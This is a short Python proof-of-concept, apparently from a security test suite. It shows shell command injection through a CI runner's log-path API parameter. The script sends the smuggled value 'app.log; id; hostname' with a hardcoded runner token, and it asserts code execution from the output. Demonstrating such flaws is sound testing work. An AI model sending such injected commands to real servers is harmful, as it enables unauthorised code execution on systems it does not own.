#!/usr/bin/env python3
"""PoC A03: Injection - shell command injection through the build-log path.

The /api/runner/logs endpoint interpolates the `path` query parameter into a
`tail` shell command. A plugin running inside the runner (placed there by the
A06 traversal or A08 swap) can inject shell metacharacters and execute
arbitrary commands in the runner container. This PoC injects from the
"outside" (as the runner itself would) and proves code execution.
"""

from __future__ import annotations

import json
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:8080"
TOKEN = "svc-ci-static-token-0001"


def runner_logs(path: str) -> dict:
    url = f"{BASE}/api/runner/logs?path={urllib.parse.quote(path, safe='')}"
    req = urllib.request.Request(url, headers={"X-Runner-Token": TOKEN})
    with urllib.request.urlopen(req, timeout=10) as resp:
        return json.load(resp)


def main() -> None:
    # Inject a second command after the tail; its output lands in the log body.
    payload = "app.log; id; hostname"
    result = runner_logs(payload)
    output = result["log"]
    print(f"injected payload: {payload!r}")
    print(f"command output (first 300 chars):\n{output[:300]}")
    assert "uid=" in output and "gid=" in output, (
        "command did not execute - PoC failed"
    )
    print("PoC A03: shell command injection via log path: SUCCESS")


if __name__ == "__main__":
    main()
